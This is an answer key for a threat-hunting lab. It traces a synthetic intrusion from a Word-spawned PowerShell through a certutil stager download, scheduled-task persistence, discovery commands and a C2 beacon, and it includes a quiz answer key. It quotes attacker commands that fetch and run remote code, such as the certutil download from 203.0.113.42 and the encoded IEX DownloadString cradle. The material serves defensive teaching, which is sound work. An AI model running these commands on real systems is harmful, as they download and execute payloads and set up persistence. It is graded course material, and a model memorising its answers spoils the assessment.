# Answers: Threat Hunting Concepts and Practices

Course: TH-200, Module 01. Worked solutions for the hunt-loop lab. All evidence is from the synthetic,
seed-200 snapshot in `../lab/telemetry/` (reproduce with `../lab/scripts/gen_telemetry.py`). Exact
ephemeral ports and the `uid` strings change if you regenerate with a different seed; the **host, user,
timestamps, parent/child relationships, destinations, and the shape of the beacon stay the same** —
that is what your write-up is graded on.

Ground truth for this dataset: **patient zero is `10.10.20.52` / `WIN-JSMITH` / `corp\jsmith`.** The
intrusion runs 13:12:04 → ~13:35 UTC on 2026-11-18.

---

## Exercise 1 — Orient

Field maps (from each `#fields` header):

| Log | Carries | Key fields for this hunt |
|-----|---------|--------------------------|
| `process_creation.log` | endpoint process starts | `parent_image`→`image` (**relationship**), `command_line`, `pid`/`ppid` (**pivot**), `host`, `user`, `ts` |
| `network_conn.log` | connection summaries | `orig_h`→`resp_h`:`resp_p` (**who talks to whom**), `ts` (**beacon timing**), `orig_bytes`/`resp_bytes` (**volume/symmetry**), `service` |
| `dns.log` | DNS queries | `query` (**domain**), `answer` (**resolved IP**), `orig_h`, `ts` |

Distinct internal workstations: `10.10.20.41` (WIN-ALOPEZ), `10.10.20.47` (WIN-RPATEL), `10.10.20.52`
(WIN-JSMITH), `10.10.20.60` (WIN-ADMIN01), plus resolver `10.10.20.10` and DC `10.10.20.5`. External
destinations in `network_conn.log`:

```bash
awk -F'\t' 'NR>3{print $5}' lab/telemetry/network_conn.log | sort -u
# 198.51.100.150 (update)  198.51.100.200 (CDN)  198.51.100.77 (C2)
# 203.0.113.11 (NTP)       203.0.113.42 (stager)
```

No verdict yet — this is step 1 (orient the data), not an accusation.

---

## Exercise 2 — Hypothesis from intel

A correct rewrite:

> **H1:** Within the hunt window, a Microsoft Office application (`WINWORD.EXE`, `EXCEL.EXE`,
> `OUTLOOK.EXE`, `POWERPNT.EXE`) is the **parent** (`parent_image`) of a script host / shell
> (`powershell.exe`, `cmd.exe`, `wscript.exe`, `cscript.exe`, `mshta.exe`, field `image`) in
> `process_creation.log`. A confirming row has an Office path in `parent_image` and a shell path in
> `image` on the same event.

ATT&CK anchor: **T1566** (Phishing) → **T1204.002** (User Execution: Malicious File) → **T1059.001**
(Command and Scripting Interpreter: PowerShell). The initial email itself (`T1566`) is **[reasoned]** —
it is not in this dataset, so you infer it from the Office→shell execution.

Why this is a good hypothesis: it names the data source, the exact fields, and a decision rule, so you
know what "confirmed" looks like before querying.

---

## Exercise 3 — Test on the endpoint

```bash
python3 -I lab/scripts/hunt_helpers.py parents lab/telemetry/process_creation.log
```

```
host         parent         -> child            flag
WIN-JSMITH   WINWORD.EXE    -> powershell.exe   <== ANOMALY: Office app spawned a shell/script host
```

or by hand:

```bash
awk -F'\t' 'NR>3 && $6 ~ /Office16/ && $7 ~ /powershell|cmd|wscript|cscript|mshta/ \
  {print $1, $2, $3, $4, $5, "parent="$6, "child="$7}' lab/telemetry/process_creation.log
```

**Confirmed — one event:**

```
2026-11-18T13:12:13Z  WIN-JSMITH  corp\jsmith  pid=5180  ppid=5120  parent=...\WINWORD.EXE  child=...\powershell.exe
command_line: powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4A...RwAKAApAA==
```

Host `WIN-JSMITH` (`10.10.20.52`), user `corp\jsmith`, 13:12:13 UTC. The `-nop -w hidden -enc`
(no-profile, hidden window, base64-encoded command) is itself suspicious, but the **Office parent** is
what makes this a confident hit.

**Why child-only filtering fails:** a filter of `image = powershell.exe` also returns this benign row:

```
2026-11-18T13:04:00Z  WIN-ALOPEZ  corp\alopez  parent=...\explorer.exe  child=...\powershell.exe
command_line: powershell.exe -NoProfile -Command Get-Service | Where-Object Status -eq Running
```

That is an admin interactively listing services — `explorer.exe` parent, legitimate command. It is the
planted false positive; the *relationship* (Office parent vs. explorer parent) is the discriminator.
Decode the `-enc` blob only to confirm intent (it is `IEX (New-Object Net.WebClient).DownloadString()`)
— you do not need to, the parent already decided it. ATT&CK for the confirmed event: **T1059.001**.

---

## Exercise 4 — Pivot into the chain

The confirmed PowerShell is `pid=5180`. Its parent is `ppid=5120`; its children have `ppid=5180`:

```bash
# parent of the shell
awk -F'\t' 'NR>3 && $4=="5120"' lab/telemetry/process_creation.log
# children of the shell
awk -F'\t' 'NR>3 && $5=="5180" {print $1, $7, $8}' lab/telemetry/process_creation.log
```

Reconstructed chain on `WIN-JSMITH` (all 2026-11-18 UTC):

| Time | pid/ppid | Process (evidence) | Tactic → Technique |
|------|----------|--------------------|--------------------|
| 13:12:04 | 5120/5008 | `OUTLOOK.EXE` → `WINWORD.EXE /n "...\Downloads\Invoice_41887.doc"` | Initial Access / User Execution → **T1566**/**T1204.002** |
| 13:12:13 | 5180/5120 | `WINWORD.EXE` → `powershell.exe -nop -w hidden -enc ...` | Execution → **T1059.001** |
| 13:12:16 | 5204/5180 | `powershell` → `cmd /c certutil -urlcache -split -f http://203.0.113.42/update/health.bin %TEMP%\health.bin` | Command & Control / Ingress Tool Transfer → **T1105** (and `certutil` LOLBin → **T1140**/**T1105**) |
| 13:12:21 | 5240/5180 | `powershell` → `schtasks /create /tn "UpdateHealthCheck" /tr "powershell ... -f %TEMP%\health.bin" /sc minute /mo 1 /ru SYSTEM` | Persistence → **T1053.005** |
| 13:12:28 | 5262/5180 | `powershell` → `whoami /groups` | Discovery → **T1033** |
| 13:12:32 | 5270/5180 | `powershell` → `net group "Domain Admins" /domain` | Discovery → **T1087.002** |

**The benign decoy:** `WIN-ADMIN01` registers a scheduled task at 13:01:35:

```
schtasks /create /tn "GoogleUpdateTaskMachineCore" /tr "...\GoogleUpdate.exe /c" /sc hourly /ru SYSTEM
```

It is **not** part of the chain: different host, parent is `svchost.exe` (not a user shell), it launches
a signed vendor binary from `Program Files` (not `%TEMP%`), and it is unrelated to the `pid 5180` tree.
This is exactly the "artefact" level of the Pyramid of Pain — `schtasks /create` alone is too noisy;
the *action path* (`%TEMP%` + relaunch of a downloaded file) is the real tell.

---

## Exercise 5 — Find the beacon (analytics-driven)

```bash
python3 -I lab/scripts/hunt_helpers.py beacons lab/telemetry/network_conn.log
```

```
count   mean_s      cv  orig_h         resp_h            port svc   verdict
   18     63.9   0.005  10.10.20.52    203.0.113.11       123 ntp   periodic-but-known(ntp)   (and 3 other hosts)
   24     60.1   0.017  10.10.20.52    198.51.100.77      443 ssl   BEACON?
   13     78.0   0.657  10.10.20.52    198.51.100.200     443 ssl   irregular
    ... other CDN channels: cv 0.385 – 0.551, irregular ...
```

**The beacon:** `10.10.20.52 → 198.51.100.77:443`, ~60.1 s mean interval, **cv ≈ 0.017**, 24
connections. Three corroborating signals beyond regularity:

1. **Destination reputation:** `198.51.100.77` is an external host the org has no business with, and it
   was resolved from the odd domain `cdn-health-check.example` (see below) — not a known SaaS/CDN.
2. **Byte volume and symmetry:** each check-in is tiny and roughly symmetric (`orig_bytes` ~280–340,
   `resp_bytes` ~300–420) — the signature of a poll/heartbeat, not content delivery. Contrast the CDN
   (`resp_bytes` tens of thousands to hundreds of thousands) and the one-shot stager download
   (`resp_bytes 1048576`).
3. **Automation vs. human:** 24 near-identical connections on a fixed cadence for ~24 minutes is a
   machine on a timer, not a person browsing.

**Why NTP is not the beacon** (even though its cv ≈ 0.005 is *lower*): it is a **known periodic
service** on udp/123 to an NTP peer, 48-byte request/48-byte reply — the textbook benign-periodic
false positive. Low cv is necessary but not sufficient; context (known service, known port, known
payload size) clears it. **Why the CDN is not the beacon:** `198.51.100.200:443` has a **high** cv
(0.39–0.66, `irregular`) and large, variable `resp_bytes` — human-driven browsing. So one benign
channel beats the beacon on regularity (NTP) and another shares its destination-port/service (CDN
HTTPS); only the *combination* of signals isolates the real C2.

**Tie it to the endpoint and DNS:**

```bash
grep cdn-health-check lab/telemetry/dns.log
# 2026-11-18T13:12:16Z ... 10.10.20.52 10.10.20.10 cdn-health-check.example A 198.51.100.77
```

The DNS lookup (13:12:16) resolves the C2 IP, sitting right after the `certutil` download (13:12:16)
and before the first beacon (13:12:30) — the same host, the same two-minute window as the process
chain. ATT&CK: **T1071.001** (Application Layer Protocol: Web) for the beacon, **T1105** for the stager
download over `203.0.113.42:80`.

---

## Exercise 6 — Capstone write-up

A complete `hunt_writeup.md` should contain at least the following.

**Scope:** patient zero `10.10.20.52` / `WIN-JSMITH` / `corp\jsmith`; activity 13:12:04 →
beacon continuing to ~13:35 UTC, 2026-11-18. No other host shows the chain (the other three produce
only benign look-alikes).

**Merged timeline (endpoint + network + DNS):**

```
13:12:04  OUTLOOK.EXE -> WINWORD.EXE opens Invoice_41887.doc            T1566 / T1204.002  [reasoned email; reproduced exec]
13:12:13  WINWORD.EXE -> powershell.exe (-enc hidden)                    T1059.001          [reproduced]
13:12:16  powershell -> cmd -> certutil download from 203.0.113.42       T1105 / T1140      [reproduced]
13:12:16  DNS A cdn-health-check.example -> 198.51.100.77                T1071.001 (C2 setup) [reproduced]
13:12:21  powershell -> schtasks "UpdateHealthCheck" /mo 1 (from %TEMP%) T1053.005          [reproduced]
13:12:28  powershell -> whoami /groups                                   T1033              [reproduced]
13:12:32  powershell -> net group "Domain Admins" /domain               T1087.002          [reproduced]
13:12:30+ 24x HTTPS beacon 10.10.20.52 -> 198.51.100.77:443, ~60s, cv~0.02  T1071.001       [reproduced]
```

**ATT&CK → data source → detection matrix** (abbreviated; `[reproduced]` unless noted):

| Technique | Data source / field | Evidence | Durable detection | Pyramid |
|-----------|---------------------|----------|-------------------|---------|
| T1204.002 / T1059.001 | process_creation `parent_image`/`image` | WINWORD → powershell | Office-app-parents-a-shell rule | TTP (high) |
| T1105 | process_creation `command_line`; conn `resp_bytes` | `certutil -urlcache -split` + 1 MB fetch | `certutil` with `-urlcache`/`-split` over HTTP | Tool/Artefact |
| T1053.005 | process_creation `command_line` | `schtasks /create` launching from `%TEMP%` | schtasks action path in `%TEMP%`/`%APPDATA%` | Artefact |
| T1071.001 | conn `ts`/`resp_h`/bytes | 24× ~60 s symmetric HTTPS | low-cv egress + non-allowlisted dest | TTP (high) |
| T1087.002 / T1033 | process_creation `command_line` | `net group "Domain Admins"`, `whoami /groups` | net/whoami discovery from a non-admin shell | Artefact |

**One durable detection (aim high):** the behavioural Sigma-style rule — *Office application is the
parent of a script host/shell* — from `content.md`'s Detection and mitigation section. It sits at the
**TTP** tier of the Pyramid of Pain: the adversary can rotate the C2 IP (`198.51.100.77`), the domain
(`cdn-health-check.example`) and the payload hash freely, but cannot keep this delivery technique
*and* evade the rule without changing how they operate. The beacon-cv rule is the second TTP-tier
detection.

**Data requirements (hunt is impossible without):** process-creation events carrying **parent image**
and **command line** (not just the child image), and network connection logs carrying **timestamp,
destination, and byte counts**. DNS logging is a strong corroborator. If any of these fields were
absent, the correct write-up entry is a **logging gap** — itself a finding to hand to engineering.

**Reproduced vs. reasoned:** everything above is `[reproduced]` from `telemetry/` except the initial
**phishing email** (`T1566`), which is inferred from the Office-document execution and is not in this
dataset, and the intent of the `-enc` blob, which you confirm by decoding but is corroborated by the
Office parent regardless.

**Hand-offs:** malicious and active (persistence + live beacon) → **hand off to Incident Response** to
contain `WIN-JSMITH`; file the two behavioural detections with **detection engineering**; record the
DNS-coverage check as a logging item.

---

## Self-check quiz

1. In one sentence, what distinguishes threat hunting from alert triage?
2. Name the five steps of the hunt loop in order.
3. A hunt confirms nothing. Is that a failure? Why or why not?
4. Your only input is a CTI report naming a technique. Which hunt type is this, and what is its main
   weakness?
5. Why is a detection built on a C2 IP address less valuable than one built on the delivery behaviour?
   Name the model that explains this.
6. Which single field turned "PowerShell is everywhere" into a confident hit in Exercise 3, and why?
7. NTP had a *lower* cv than the C2 beacon yet was not the beacon. Give two reasons it was cleared.
8. What does an ATT&CK technique's "Data Sources" annotation tell a hunter, and what does reading it in
   reverse reveal?
9. On the Hunting Maturity Model, what capability most distinguishes HM4 from HM2?
10. Give one data requirement without which the Exercise 3/4 hunt could not have been run.

### Answer key

1. Hunting is **proactive and hypothesis-driven** — the hunter starts it from a hypothesis; triage is
   **reactive**, started by a tool that already fired an alert.
2. **Hypothesis → Data → Analysis → Findings → Feedback** (feedback loops back to new hypotheses /
   detections).
3. **Not a failure.** A disproven hypothesis documents coverage ("we looked, it's not here"), often
   exposes a logging gap, and can yield a baseline. Only an unrecorded or untestable hunt is wasted.
4. **Intelligence-driven.** Main weakness: it is only as good and as current as the intel — it inherits
   the report's blind spots and goes stale as the adversary re-tools.
5. An IP is at the bottom of the **Pyramid of Pain** — trivial to rotate, so the detection expires
   almost immediately; a **behaviour/TTP** is at the top — evading it forces the adversary to change
   how they operate, so the detection lasts. The model is the **Pyramid of Pain**.
6. The **`parent_image`** field. `powershell.exe` as a child is ubiquitous and benign (e.g. the
   `explorer.exe`-parented admin `Get-Service`); an **Office app** as the *parent* of a shell has no
   legitimate reason to occur, so the relationship, not the child, is the discriminator.
7. (any two) It is a **known periodic service** on its expected **port (udp/123)** to an NTP peer; its
   **payloads are tiny and fixed** (48/48 bytes) matching the protocol; and it is **allow-listed** as
   benign-periodic. Low cv alone is necessary but not sufficient — context clears it.
8. It names the **telemetry/data component** that reveals the technique (e.g. *Process: Process
   Creation*), i.e. which log to query. **Read in reverse**, it reveals which techniques you are
   **blind to** because you don't collect the matching data — a coverage map.
9. **HM4 (Leading) automates its successful hunts**; HM2 (Procedural) can follow and apply others'
   procedures with good data but does not yet create/automate its own. (HM3 creates; HM4 automates.)
10. Process-creation events that include the **parent image** (and command line) — without the
    parent/child relationship the Office→shell hypothesis cannot be tested. (Also acceptable: the
    `command_line` field for the chain in Ex. 4.)
